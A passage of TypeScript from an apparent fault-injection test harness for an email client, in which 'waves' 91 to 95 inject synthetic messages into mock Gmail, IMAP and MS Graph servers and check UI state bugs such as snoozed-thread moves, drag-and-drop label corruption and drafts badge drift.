    return `ok=${baselines.ok && uiRes.ok} gmailInboxDelta=${uiRes.gmailInboxBadgeDelta} gmailPromoDelta=${uiRes.gmailPromotionsBadgeDelta} gmailPromoLeak=${uiRes.gmailPromotionsViewShowsPartialTrash} gmailPrimaryDelta=${uiRes.gmailPrimaryTabBadgeDelta} gmailPrimaryLeak=${uiRes.gmailPrimaryCategoryShowsPartialTrash} ewsFocusedDelta=${uiRes.ewsFocusedBadgeDelta} ewsFocusedLeak=${uiRes.ewsFocusedViewShowsPartialTrash} ewsOtherDelta=${uiRes.ewsOtherBadgeDelta} ewsOtherLeak=${uiRes.ewsOtherViewShowsPartialTrash}`;
  });
}

/**
 * Wave 91: Live UI Snoozed Thread MoveToFolderDialog ("Inbox") Blackhole &
 * Starred+Snoozed Sidebar Badge Drift (Gmail + IMAP).
 *
 * 1. Injects one fresh INBOX message into Gmail and one into IMAP, then syncs.
 * 2. On Gmail: stars the thread, records Sidebar Starred badge, snoozes it,
 *    verifies it is hidden from Starred view while checking whether Sidebar Starred
 *    badge decremented (targets `getStarredCount()` in `src/services/db/threads.ts:280-293`),
 *    then opens Snoozed view and uses `MoveToFolderDialog` -> "Inbox" (targets
 *    `MoveToFolderDialog.tsx:221-262`).
 * 3. On IMAP: snoozes the thread, opens Snoozed view, and uses `MoveToFolderDialog` -> "Inbox"
 *    (targets `applyLocalDbUpdate('moveToFolder')` in `src/services/emailActions.ts:356-392`).
 * 4. Verifies both threads actually clear `is_snoozed` / `'SNOOZED'`, leave Snoozed view,
 *    decrement the Snoozed badge, and reappear visibly in Inbox.
 */
async function runWave91UiSnoozedMoveToFolderAndStarredBadgeDrift(manifest: ChaosManifest): Promise<void> {
  console.log("\n=== WAVE 91: Snoozed Thread MoveToFolderDialog Blackhole & Starred+Snoozed Badge Drift ===");
  const ep = manifest.endpoints;
  const gmailMb = manifest.mailboxes.find((m) => m.providerKind === "gmail");
  const imapMb = manifest.mailboxes.find((m) => m.providerKind === "imap");
  if (!gmailMb || !imapMb) return;

  const ts = Date.now();
  const gmailStarredSnoozedSubject = `[W91-Gmail-SnoozedMoveInbox-${ts}]`;
  const imapSnoozedSubject = `[W91-Imap-SnoozedMoveInbox-${ts}]`;

  await safeAttack("wave91-inject", gmailMb.accountId, "gmail-inject-wave91-thread", async () => {
    const raw = [
      `From: Wave91 Gmail Sender <w91-gmail-${ts}@example.test>`,
      `To: ${gmailMb.email}`,
      `Subject: ${gmailStarredSnoozedSubject}`,
      `Date: ${new Date().toUTCString()}`,
      `Message-ID: <wave91-gmail-${ts}@example.test>`,
      `MIME-Version: 1.0`,
      `Content-Type: text/plain; charset=UTF-8`,
      ``,
      `Wave 91 Gmail starred+snoozed MoveToFolderDialog test body.`,
    ].join("\r\n");
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: "gmail",
      email: gmailMb.email,
      rawBase64: Buffer.from(raw, "utf8").toString("base64"),
    });
    return gmailStarredSnoozedSubject;
  });

  await safeAttack("wave91-inject", imapMb.accountId, "imap-inject-wave91-thread", async () => {
    const raw = [
      `From: Wave91 IMAP Sender <w91-imap-${ts}@example.test>`,
      `To: ${imapMb.email}`,
      `Subject: ${imapSnoozedSubject}`,
      `Date: ${new Date().toUTCString()}`,
      `Message-ID: <wave91-imap-${ts}@example.test>`,
      `MIME-Version: 1.0`,
      `Content-Type: text/plain; charset=UTF-8`,
      ``,
      `Wave 91 IMAP snoozed MoveToFolderDialog test body.`,
    ].join("\r\n");
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: "imap",
      email: imapMb.email,
      rawBase64: Buffer.from(raw, "utf8").toString("base64"),
    });
    return imapSnoozedSubject;
  });

  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3_500));

  await safeAttack("wave91-snoozed-move-to-folder", `${gmailMb.accountId}+${imapMb.accountId}`, "ui-snoozed-move-to-folder", async () => {
    const uiRes = await adminFaultJson<{
      ok: boolean;
      error?: string;
      gmailStarredBeforeSnoozeBadge: number;
      gmailStarredAfterSnoozeBadge: number;
      gmailStarredViewShowsSnoozed: boolean;
      gmailSnoozedInitially: boolean;
      gmailMovedHasInboxLabel: boolean;
      gmailMovedStillIsSnoozed: boolean;
      gmailMovedStillHasSnoozedLabel: boolean;
      gmailInboxShowsMoved: boolean;
      gmailSnoozedViewStillShowsMoved: boolean;
      gmailSnoozedBadgeDeltaAfterMove: number;
      imapSnoozedInitially: boolean;
      imapMovedHasInboxLabel: boolean;
      imapMovedStillIsSnoozed: boolean;
      imapMovedStillHasSnoozedLabel: boolean;
      imapInboxShowsMoved: boolean;
      imapSnoozedViewStillShowsMoved: boolean;
      imapSnoozedBadgeDeltaAfterMove: number;
    }>(ep.adminUrl, "/fault/ui-wave91-snoozed-move-to-folder", {
      gmailAccountId: gmailMb.accountId,
      gmailEmail: gmailMb.email,
      imapAccountId: imapMb.accountId,
      imapEmail: imapMb.email,
      gmailStarredSnoozedSubject,
      imapSnoozedSubject,
    });

    await adminFault(ep.adminUrl, "/fault/record-ui-wave91-snoozed-move-to-folder", {
      gmailAccountId: gmailMb.accountId,
      gmailEmail: gmailMb.email,
      imapAccountId: imapMb.accountId,
      imapEmail: imapMb.email,
      gmailStarredSnoozedSubject,
      imapSnoozedSubject,
      ok: uiRes.ok,
      error: uiRes.error ?? null,
      gmailStarredBeforeSnoozeBadge: uiRes.gmailStarredBeforeSnoozeBadge,
      gmailStarredAfterSnoozeBadge: uiRes.gmailStarredAfterSnoozeBadge,
      gmailStarredViewShowsSnoozed: uiRes.gmailStarredViewShowsSnoozed,
      gmailSnoozedInitially: uiRes.gmailSnoozedInitially,
      gmailMovedHasInboxLabel: uiRes.gmailMovedHasInboxLabel,
      gmailMovedStillIsSnoozed: uiRes.gmailMovedStillIsSnoozed,
      gmailMovedStillHasSnoozedLabel: uiRes.gmailMovedStillHasSnoozedLabel,
      gmailInboxShowsMoved: uiRes.gmailInboxShowsMoved,
      gmailSnoozedViewStillShowsMoved: uiRes.gmailSnoozedViewStillShowsMoved,
      gmailSnoozedBadgeDeltaAfterMove: uiRes.gmailSnoozedBadgeDeltaAfterMove,
      imapSnoozedInitially: uiRes.imapSnoozedInitially,
      imapMovedHasInboxLabel: uiRes.imapMovedHasInboxLabel,
      imapMovedStillIsSnoozed: uiRes.imapMovedStillIsSnoozed,
      imapMovedStillHasSnoozedLabel: uiRes.imapMovedStillHasSnoozedLabel,
      imapInboxShowsMoved: uiRes.imapInboxShowsMoved,
      imapSnoozedViewStillShowsMoved: uiRes.imapSnoozedViewStillShowsMoved,
      imapSnoozedBadgeDeltaAfterMove: uiRes.imapSnoozedBadgeDeltaAfterMove,
    });

    return `ok=${uiRes.ok} starredBadge=${uiRes.gmailStarredBeforeSnoozeBadge}->${uiRes.gmailStarredAfterSnoozeBadge} gmail(inInbox=${uiRes.gmailInboxShowsMoved},stillSnoozed=${uiRes.gmailMovedStillIsSnoozed},stillLabel=${uiRes.gmailMovedStillHasSnoozedLabel},snzView=${uiRes.gmailSnoozedViewStillShowsMoved}) imap(inInbox=${uiRes.imapInboxShowsMoved},stillSnoozed=${uiRes.imapMovedStillIsSnoozed},stillLabel=${uiRes.imapMovedStillHasSnoozedLabel},snzView=${uiRes.imapSnoozedViewStillShowsMoved})`;
  });
}

/**
 * Wave 92: Live UI Drag-and-Drop (`DndProvider.tsx`) Sidebar Corruption
 * (Gmail + MS Graph).
 *
 * 1. Injects two Gmail INBOX messages and one MS Graph INBOX message, then syncs.
 * 2. Gmail Attack 1: Drags an INBOX thread card onto Sidebar "Starred".
 *    Targets `resolveLabelChange("starred", "inbox")` (`DndProvider.tsx:86`), which
 *    returns `{ addLabelIds: ["STARRED"], removeLabelIds: ["INBOX"] }` — silently archiving
 *    the thread and failing to set `threads.is_starred = 1`.
 * 3. Gmail Attack 3: Drags an INBOX thread card onto Sidebar "Snoozed".
 *    Targets `resolveLabelChange("snoozed", "inbox")` (`DndProvider.tsx:86`), which
 *    strips `INBOX` and inserts a raw `'SNOOZED'` label while leaving `is_snoozed = 0`,
 *    blackholing the thread out of Inbox without snoozing it.
 * 4. MS Graph Attack 2: Drags an INBOX thread card onto Sidebar "Trash", then syncs.
 *    Targets `DndProvider.tsx:124-128` calling `addThreadLabel("TRASH")` (moves to deleteditems)
 *    followed by `removeThreadLabel("INBOX")` -> `msgraphProvider.removeLabel("INBOX")`
 *    (`msgraphProvider.ts:274-276`), which calls `archive()`, moving the email OUT OF Trash
 *    into Archive on the server!
 */
async function runWave92UiDndSidebarCorruption(manifest: ChaosManifest): Promise<void> {
  console.log("\n=== WAVE 92: Drag-and-Drop (DndProvider) Sidebar Corruption (Starred / Trash / Snoozed) ===");
  const ep = manifest.endpoints;
  const gmailMb = manifest.mailboxes.find((m) => m.providerKind === "gmail");
  const graphMb = manifest.mailboxes.find((m) => m.providerKind === "msgraph");
  if (!gmailMb || !graphMb) return;

  const ts = Date.now();
  const gmailStarSubject = `[W92-Gmail-DndStarred-${ts}]`;
  const gmailSnoozeSubject = `[W92-Gmail-DndSnoozed-${ts}]`;
  const graphTrashSubject = `[W92-Graph-DndTrash-${ts}]`;

  await safeAttack("wave92-inject", gmailMb.accountId, "gmail-inject-wave92-star-thread", async () => {
    const raw = [
      `From: Wave92 Star Sender <w92-star-${ts}@example.test>`,
      `To: ${gmailMb.email}`,
      `Subject: ${gmailStarSubject}`,
      `Date: ${new Date().toUTCString()}`,
      `Message-ID: <wave92-star-${ts}@example.test>`,
      `MIME-Version: 1.0`,
      `Content-Type: text/plain; charset=UTF-8`,
      ``,
      `Wave 92 Gmail drag-to-Starred test body.`,
    ].join("\r\n");
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: "gmail",
      email: gmailMb.email,
      rawBase64: Buffer.from(raw, "utf8").toString("base64"),
    });
    return gmailStarSubject;
  });

  await safeAttack("wave92-inject", gmailMb.accountId, "gmail-inject-wave92-snooze-thread", async () => {
    const raw = [
      `From: Wave92 Snooze Sender <w92-snooze-${ts}@example.test>`,
      `To: ${gmailMb.email}`,
      `Subject: ${gmailSnoozeSubject}`,
      `Date: ${new Date().toUTCString()}`,
      `Message-ID: <wave92-snooze-${ts}@example.test>`,
      `MIME-Version: 1.0`,
      `Content-Type: text/plain; charset=UTF-8`,
      ``,
      `Wave 92 Gmail drag-to-Snoozed test body.`,
    ].join("\r\n");
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: "gmail",
      email: gmailMb.email,
      rawBase64: Buffer.from(raw, "utf8").toString("base64"),
    });
    return gmailSnoozeSubject;
  });

  await safeAttack("wave92-inject", graphMb.accountId, "graph-inject-wave92-trash-thread", async () => {
    const raw = [
      `From: Wave92 Graph Trash Sender <w92-graph-${ts}@example.test>`,
      `To: ${graphMb.email}`,
      `Subject: ${graphTrashSubject}`,
      `Date: ${new Date().toUTCString()}`,
      `Message-ID: <wave92-graph-${ts}@example.test>`,
      `MIME-Version: 1.0`,
      `Content-Type: text/plain; charset=UTF-8`,
      ``,
      `Wave 92 MS Graph drag-to-Trash test body.`,
    ].join("\r\n");
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: "msgraph",
      email: graphMb.email,
      rawBase64: Buffer.from(raw, "utf8").toString("base64"),
    });
    return graphTrashSubject;
  });

  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3_500));

  await safeAttack("wave92-dnd-sidebar-corruption", `${gmailMb.accountId}+${graphMb.accountId}`, "ui-dnd-sidebar-corruption", async () => {
    const uiRes = await adminFaultJson<{
      ok: boolean;
      error?: string;
      gmailStarDragPerformed: boolean;
      gmailStarLabelsAfter: string[];
      gmailStarIsStarredFlagAfter: number;
      gmailStarStillVisibleInInbox: boolean;
      graphTrashDragPerformed: boolean;
      graphTrashLabelsAfterSync: string[];
      graphTrashVisibleInTrashAfterSync: boolean;
      gmailSnoozeDragPerformed: boolean;
      gmailSnoozeLabelsAfter: string[];
      gmailSnoozeIsSnoozedFlagAfter: number;
      gmailSnoozeStillVisibleInInbox: boolean;
    }>(ep.adminUrl, "/fault/ui-wave92-dnd-sidebar-corruption", {
      gmailAccountId: gmailMb.accountId,
      gmailEmail: gmailMb.email,
      graphAccountId: graphMb.accountId,
      graphEmail: graphMb.email,
      gmailStarSubject,
      gmailSnoozeSubject,
      graphTrashSubject,
    });

    await adminFault(ep.adminUrl, "/fault/record-ui-wave92-dnd-sidebar-corruption", {
      gmailAccountId: gmailMb.accountId,
      gmailEmail: gmailMb.email,
      graphAccountId: graphMb.accountId,
      graphEmail: graphMb.email,
      gmailStarSubject,
      gmailSnoozeSubject,
      graphTrashSubject,
      ok: uiRes.ok,
      error: uiRes.error ?? null,
      gmailStarDragPerformed: uiRes.gmailStarDragPerformed,
      gmailStarLabelsAfter: uiRes.gmailStarLabelsAfter,
      gmailStarIsStarredFlagAfter: uiRes.gmailStarIsStarredFlagAfter,
      gmailStarStillVisibleInInbox: uiRes.gmailStarStillVisibleInInbox,
      graphTrashDragPerformed: uiRes.graphTrashDragPerformed,
      graphTrashLabelsAfterSync: uiRes.graphTrashLabelsAfterSync,
      graphTrashVisibleInTrashAfterSync: uiRes.graphTrashVisibleInTrashAfterSync,
      gmailSnoozeDragPerformed: uiRes.gmailSnoozeDragPerformed,
      gmailSnoozeLabelsAfter: uiRes.gmailSnoozeLabelsAfter,
      gmailSnoozeIsSnoozedFlagAfter: uiRes.gmailSnoozeIsSnoozedFlagAfter,
      gmailSnoozeStillVisibleInInbox: uiRes.gmailSnoozeStillVisibleInInbox,
    });

    return `ok=${uiRes.ok} star(labels=[${uiRes.gmailStarLabelsAfter.join(",")}],flag=${uiRes.gmailStarIsStarredFlagAfter},inInbox=${uiRes.gmailStarStillVisibleInInbox}) graphTrash(postSyncLabels=[${uiRes.graphTrashLabelsAfterSync.join(",")}],inTrash=${uiRes.graphTrashVisibleInTrashAfterSync}) snooze(labels=[${uiRes.gmailSnoozeLabelsAfter.join(",")}],isSnoozed=${uiRes.gmailSnoozeIsSnoozedFlagAfter},inInbox=${uiRes.gmailSnoozeStillVisibleInInbox})`;
  });
}

/**
 * Wave 93: Bundled Inbox (`EmailList.tsx` + `src/services/db/bundleRules.ts`) Corruption:
 * - Attack 1: `getBundleSummaries()` (`src/services/db/bundleRules.ts:170-190`) does not exclude
 *   `TRASH`/`SPAM`/`SNOOZED` or held `bundled_threads` (`held_until > now`), and `EmailList.tsx:883-885`
 *   does not exclude `heldThreadIds` when expanding a bundle.
 * - Attack 2: Searching in Inbox (`EmailList.tsx:385-393, 865-935`) hides matching bundled threads
 *   behind collapsed bundle rows with unfiltered DB counts AND suppresses the empty state on zero-match
 *   searches.
 * - Attack 3: Switching Inbox `readFilter` to `"unread"` (`EmailList.tsx:865-935`) still renders
 *   read-only bundle rows with unfiltered DB counts even when 0 unread threads exist in that category.
 */
async function runWave93UiBundledInboxCorruption(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const ts = Date.now();
  const gmailMb = manifest.mailboxes.find((m) => m.accountId === "gmail-1");
  if (!gmailMb) return;

  const newsletterTargetSubject = `Wave93NewsletterTarget-${ts}`;
  const newsletterReadSubject = `Wave93NewsletterRead-${ts}`;
  const newsletterHeldSubject = `Wave93NewsletterHeld-${ts}`;
  const newsletterPartialTrashSubject = `Wave93NewsletterPartialTrash-${ts}`;
  const zeroMatchQuery = `Wave93NoMatchZzzz-${ts}`;

  await safeAttack("wave93-inject", gmailMb.accountId, "inject-wave93-bundled-threads", async () => {
    const rawTarget = buildMimeMessage({
      from: `Tech Digest <digest-target-${ts}@example.test>`,
      to: [gmailMb.email],
      subject: newsletterTargetSubject,
      date: new Date(Date.now() - 40_000),
      messageId: `<wave93-target-${ts}@example.test>`,
      textBody: `Wave 93 active unread newsletter target ${ts}.`,
    });
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: gmailMb.providerKind,
      email: gmailMb.email,
      mailbox: "INBOX",
      rawBase64: rawTarget.toString("base64"),
    });

    const rawRead = buildMimeMessage({
      from: `Tech Digest <digest-read-${ts}@example.test>`,
      to: [gmailMb.email],
      subject: newsletterReadSubject,
      date: new Date(Date.now() - 30_000),
      messageId: `<wave93-read-${ts}@example.test>`,
      textBody: `Wave 93 active read newsletter ${ts}.`,
    });
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: gmailMb.providerKind,
      email: gmailMb.email,
      mailbox: "INBOX",
      rawBase64: rawRead.toString("base64"),
    });

    const rawHeld = buildMimeMessage({
      from: `Weekend Digest <digest-held-${ts}@example.test>`,
      to: [gmailMb.email],
      subject: newsletterHeldSubject,
      date: new Date(Date.now() - 20_000),
      messageId: `<wave93-held-${ts}@example.test>`,
      textBody: `Wave 93 held newsletter for scheduled delivery ${ts}.`,
    });
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: gmailMb.providerKind,
      email: gmailMb.email,
      mailbox: "INBOX",
      rawBase64: rawHeld.toString("base64"),
    });

    // Partial-trash thread: root in INBOX + reply in TRASH (same thread -> both INBOX and TRASH labels)
    const partialRootMsgId = `<wave93-partial-root-${ts}@example.test>`;
    const rawPartialRoot = buildMimeMessage({
      from: `Promo Digest <digest-trash-${ts}@example.test>`,
      to: [gmailMb.email],
      subject: newsletterPartialTrashSubject,
      date: new Date(Date.now() - 10_000),
      messageId: partialRootMsgId,
      textBody: `Wave 93 partial-trash root newsletter ${ts}.`,
    });
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: gmailMb.providerKind,
      email: gmailMb.email,
      mailbox: "INBOX",
      rawBase64: rawPartialRoot.toString("base64"),
    });

    const rawPartialTrashReply = buildMimeMessage({
      from: `Promo Digest <digest-trash-${ts}@example.test>`,
      to: [gmailMb.email],
      subject: newsletterPartialTrashSubject,
      date: new Date(Date.now() - 5_000),
      messageId: `<wave93-partial-trash-${ts}@example.test>`,
      inReplyTo: partialRootMsgId,
      references: [partialRootMsgId],
      textBody: `Wave 93 trashed reply in partial-trash thread ${ts}.`,
    });
    await adminFault(ep.adminUrl, "/fault/inject-raw", {
      providerKind: gmailMb.providerKind,
      email: gmailMb.email,
      mailbox: "TRASH",
      rawBase64: rawPartialTrashReply.toString("base64"),
    });

    return `injected=4 threads (5 messages)`;
  });

  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3_500));

  await safeAttack("wave93-bundled-inbox-corruption", gmailMb.accountId, "ui-bundled-inbox-corruption", async () => {
    const uiRes = await adminFaultJson<{
      ok: boolean;
      error?: string;
      bundleRowRendered: boolean;
      bundleCountInitial: number;
      bundlePreviewInitial: string;
      expandedShowsHeldThread: boolean;
      expandedShowsPartialTrashThread: boolean;
      matchingSearchShowsTargetThread: boolean;
      matchingSearchBundleCount: number | null;
      zeroMatchSearchShowsPhantomBundle: boolean;
      zeroMatchSearchShowsEmptyState: boolean;
      unreadFilterShowsReadOnlyBundle: boolean;
      unreadFilterBundleCount: number | null;
    }>(ep.adminUrl, "/fault/ui-wave93-bundled-inbox-corruption", {
      gmailAccountId: gmailMb.accountId,
      gmailEmail: gmailMb.email,
      newsletterTargetSubject,
      newsletterReadSubject,
      newsletterHeldSubject,
      newsletterPartialTrashSubject,
      zeroMatchQuery,
    });

    await adminFault(ep.adminUrl, "/fault/record-ui-wave93-bundled-inbox-corruption", {
      gmailAccountId: gmailMb.accountId,
      gmailEmail: gmailMb.email,
      newsletterTargetSubject,
      newsletterReadSubject,
      newsletterHeldSubject,
      newsletterPartialTrashSubject,
      zeroMatchQuery,
      ok: uiRes.ok,
      error: uiRes.error ?? null,
      bundleRowRendered: uiRes.bundleRowRendered,
      bundleCountInitial: uiRes.bundleCountInitial,
      bundlePreviewInitial: uiRes.bundlePreviewInitial,
      expandedShowsHeldThread: uiRes.expandedShowsHeldThread,
      expandedShowsPartialTrashThread: uiRes.expandedShowsPartialTrashThread,
      matchingSearchShowsTargetThread: uiRes.matchingSearchShowsTargetThread,
      matchingSearchBundleCount: uiRes.matchingSearchBundleCount,
      zeroMatchSearchShowsPhantomBundle: uiRes.zeroMatchSearchShowsPhantomBundle,
      zeroMatchSearchShowsEmptyState: uiRes.zeroMatchSearchShowsEmptyState,
      unreadFilterShowsReadOnlyBundle: uiRes.unreadFilterShowsReadOnlyBundle,
      unreadFilterBundleCount: uiRes.unreadFilterBundleCount,
    });

    return `ok=${uiRes.ok} count=${uiRes.bundleCountInitial} heldExpanded=${uiRes.expandedShowsHeldThread} trashExpanded=${uiRes.expandedShowsPartialTrashThread} searchTargetVisible=${uiRes.matchingSearchShowsTargetThread} zeroMatchBundle=${uiRes.zeroMatchSearchShowsPhantomBundle} zeroMatchEmpty=${uiRes.zeroMatchSearchShowsEmptyState} unreadReadOnlyBundle=${uiRes.unreadFilterShowsReadOnlyBundle}(${uiRes.unreadFilterBundleCount})`;
  });
}

/**
 * Wave 94: Opened-Unread Zombie Resurrection & Sidebar Drafts Badge Trash Leak.
 *
 * - Attack 1 & 2: In Inbox with `readFilter="unread"`, opening unread threads records them in
 *   `openedUnreadIds` (`EmailList.tsx:218-223`). When those threads are subsequently moved to TRASH
 *   or ARCHIVED on the server and synced, `EmailList.tsx:513-524` blindly re-fetches `openedUnreadIds`
 *   via `getThreadById()` without checking `TRASH`/`SPAM`/`SNOOZED` or `INBOX` membership, resurrecting
 *   the trashed/archived threads as zombie rows in Inbox.
 * - Attack 3: In the "Unread" Smart Folder (`sf-unread`), opening an unread thread and moving it to
 *   SPAM on the server + syncing resurrects the spammed thread via the same `openedUnreadIds` path.
 * - Attack 4: A thread carrying both `DRAFT` and `TRASH` labels is hidden from the Drafts list
 *   (`getThreadsForAccount` excludes TRASH/SPAM), yet `getDraftCountForAccount`
 *   (`src/services/db/threads.ts:268-278`) counts it, causing the Sidebar Drafts badge to overcount.
 */
async function runWave94UiOpenedUnreadZombieAndDraftBadgeLeak(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const ts = Date.now();
  const gmailMb = manifest.mailboxes.find((m) => m.accountId === "gmail-1");
  if (!gmailMb) return;

  const unreadTrashSubject = `Wave94UnreadTrash-${ts}`;
  const unreadArchiveSubject = `Wave94UnreadArchive-${ts}`;
  const sfUnreadSpamSubject = `Wave94SfUnreadSpam-${ts}`;
  const trashedDraftSubject = `Wave94TrashedDraft-${ts}`;

  await safeAttack("wave94-inject", gmailMb.accountId, "inject-wave94-threads", async () => {
    const injectMsg = async (subject: string, mailbox: string, offsetMs: number, idSuffix: string) => {
      const raw = buildMimeMessage({
        from: `Wave 94 Sender <wave94-${idSuffix}-${ts}@example.test>`,
        to: [gmailMb.email],
        subject,
        date: new Date(Date.now() - offsetMs),
        messageId: `<wave94-${idSuffix}-${ts}@example.test>`,
        textBody: `Wave 94 probe ${idSuffix} (${ts}).`,
      });
      await adminFault(ep.adminUrl, "/fault/inject-raw", {
        providerKind: gmailMb.providerKind,
        email: gmailMb.email,
        mailbox,
        rawBase64: raw.toString("base64"),
      });
    };

    await injectMsg(unreadTrashSubject, "INBOX", 40_000, "unread-trash");
    await injectMsg(unreadArchiveSubject, "INBOX", 30_000, "unread-archive");
    await injectMsg(sfUnreadSpamSubject, "INBOX", 20_000, "sf-unread-spam");
    await injectMsg(trashedDraftSubject, "DRAFT", 10_000, "trashed-draft");

    // Add TRASH label to the injected DRAFT message on the Gmail server so the thread has both DRAFT and TRASH
    const auth = { Authorization: `Bearer ${gmailMb.secret}`, "Content-Type": "application/json" };
    const listRes = (await (
      await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages?q=${encodeURIComponent(trashedDraftSubject)}`, {
        headers: auth,
      })
    ).json()) as { messages?: Array<{ id: string }> };
    for (const m of listRes.messages ?? []) {
      const modRes = await fetch(`${ep.gmailUrl}/gmail/v1/users/me/messages/${m.id}/modify`, {
        method: "POST",
        headers: auth,
        body: JSON.stringify({ addLabelIds: ["TRASH"] }),
      });
      if (!modRes.ok) throw new Error(`Failed to add TRASH to draft ${m.id}: HTTP ${modRes.status}`);
    }

    return `injected=4 threads (trash, archive, spam, trashedDraft)`;
  });

  await adminFault(ep.adminUrl, "/fault/trigger-sync");
  await new Promise((r) => setTimeout(r, 3_500));

  await safeAttack("wave94-opened-unread-zombie", gmailMb.accountId, "ui-opened-unread-zombie-and-draft-badge", async () => {
    const uiRes = await adminFaultJson<{
      ok: boolean;
      error?: string;
      inboxUnreadSawTrashTargetBefore: boolean;
      inboxUnreadStillShowsTrashed: boolean;
      sqliteTrashTargetLabelsAfter: string[];
      inboxUnreadSawArchiveTargetBefore: boolean;
      inboxUnreadStillShowsArchived: boolean;
      sqliteArchiveTargetLabelsAfter: string[];
      sfUnreadSawSpamTargetBefore: boolean;
      sfUnreadStillShowsSpammed: boolean;
      sqliteSpamTargetLabelsAfter: string[];
      draftsBadgeCount: number | null;
      draftsVisibleCount: number;
      draftsViewShowsTrashedDraft: boolean;
      expectedNonTrashDraftCount: number;
      rawDraftCountIncludingTrash: number;
    }>(ep.adminUrl, "/fault/ui-wave94-opened-unread-zombie", {
      gmailAccountId: gmailMb.accountId,
      gmailEmail: gmailMb.email,
      gmailUrl: ep.gmailUrl,
      gmailSecret: gmailMb.secret,
      unreadTrashSubject,
      unreadArchiveSubject,
      sfUnreadSpamSubject,
      trashedDraftSubject,
    });

    await adminFault(ep.adminUrl, "/fault/record-ui-wave94-opened-unread-zombie", {
      gmailAccountId: gmailMb.accountId,
      gmailEmail: gmailMb.email,
      unreadTrashSubject,
      unreadArchiveSubject,
      sfUnreadSpamSubject,
      trashedDraftSubject,
      ok: uiRes.ok,
      error: uiRes.error ?? null,
      inboxUnreadSawTrashTargetBefore: uiRes.inboxUnreadSawTrashTargetBefore,
      inboxUnreadStillShowsTrashed: uiRes.inboxUnreadStillShowsTrashed,
      sqliteTrashTargetLabelsAfter: uiRes.sqliteTrashTargetLabelsAfter,
      inboxUnreadSawArchiveTargetBefore: uiRes.inboxUnreadSawArchiveTargetBefore,
      inboxUnreadStillShowsArchived: uiRes.inboxUnreadStillShowsArchived,
      sqliteArchiveTargetLabelsAfter: uiRes.sqliteArchiveTargetLabelsAfter,
      sfUnreadSawSpamTargetBefore: uiRes.sfUnreadSawSpamTargetBefore,
      sfUnreadStillShowsSpammed: uiRes.sfUnreadStillShowsSpammed,
      sqliteSpamTargetLabelsAfter: uiRes.sqliteSpamTargetLabelsAfter,
      draftsBadgeCount: uiRes.draftsBadgeCount,
      draftsVisibleCount: uiRes.draftsVisibleCount,
      draftsViewShowsTrashedDraft: uiRes.draftsViewShowsTrashedDraft,
      expectedNonTrashDraftCount: uiRes.expectedNonTrashDraftCount,
      rawDraftCountIncludingTrash: uiRes.rawDraftCountIncludingTrash,
    });

    return `ok=${uiRes.ok} trashZombie=${uiRes.inboxUnreadStillShowsTrashed} archiveZombie=${uiRes.inboxUnreadStillShowsArchived} sfSpamZombie=${uiRes.sfUnreadStillShowsSpammed} draftsBadge=${uiRes.draftsBadgeCount}/${uiRes.expectedNonTrashDraftCount}(raw=${uiRes.rawDraftCountIncludingTrash})`;
  });
}

/**
 * Wave 95: Live Sidebar Drafts Badge Desync on Draft Delete & Mixed INBOX+DRAFT Trash/Spam.
 *
 * Targets:
 *  1. `src/services/gmail/draftDeletion.ts:23-71` (`pruneDeletedDraftMessagesLocally`):
 *     Deleting a draft from Drafts view (ContextMenu -> Delete) updates SQLite and removes the row
 *     from `useThreadStore`, but NEVER dispatches `draft-count-changed` or `suitemail-thread-changed`,
 *     leaving the Sidebar Drafts badge stuck at a stale higher count.
 *  2. `src/components/layout/Sidebar.tsx:483-500` (`unreadHandler` on `suitemail-thread-changed`):
 *     Trashing or reporting Spam on a mixed INBOX+DRAFT thread from Inbox dispatches
 *     `suitemail-thread-changed` (NOT `draft-count-changed`). `Sidebar.tsx` refreshes inbox/starred/
 *     snoozed/smart-folder counts, but NEVER refreshes `draftCount`, leaving the Sidebar Drafts badge
 *     stuck at a stale higher count even though SQLite's `getDraftCountForAccount()` immediately dropped.
 */
async function runWave95UiDraftBadgeLiveDesync(manifest: ChaosManifest): Promise<void> {
  const ep = manifest.endpoints;
  const gmailMb = manifest.mailboxes.find((mb) => mb.accountId === "gmail-1");
  if (!gmailMb) return;

  const ts = Date.now();
  const standaloneDraftSubject = `Wave95 Standalone Draft Delete ${ts}`;
  const mixedTrashSubject = `Wave95 Mixed InboxDraft Trash ${ts}`;
  const mixedSpamSubject = `Wave95 Mixed InboxDraft Spam ${ts}`;

  await safeAttack("wave95-inject", gmailMb.accountId, "inject-wave95-draft-threads", async () => {
    const auth = { Authorization: `Bearer ${gmailMb.secret}`, "Content-Type": "application/json" };

    // 1. Create a real standalone Gmail draft via POST /gmail/v1/users/me/drafts
    const draftRaw = buildMimeMessage({
      from: gmailMb.email,
      to: [`recipient-wave95-${ts}@example.test`],
      subject: standaloneDraftSubject,
      date: new Date(Date.now() - 30_000),
      messageId: `<wave95-standalone-draft-${ts}@example.test>`,
      textBody: `Wave 95 standalone draft body (${ts}).`,
    });
    const draftRes = await fetch(`${ep.gmailUrl}/gmail/v1/users/me/drafts`, {
      method: "POST",
      headers: auth,
      body: JSON.stringify({ message: { raw: draftRaw.toString("base64url") } }),
    });
    if (!draftRes.ok) throw new Error(`Gmail POST /drafts failed: HTTP ${draftRes.status}`);

    // 2. Inject two INBOX messages and add DRAFT label to each on the Gmail server
    const injectMixed = async (subject: string, offsetMs: number, idSuffix: string) => {
      const raw = buildMimeMessage({
        from: `Wave 95 Sender <wave95-${idSuffix}-${ts}@example.test>`,
        to: [gmailMb.email],
        subject,
        date: new Date(Date.now() - offsetMs),
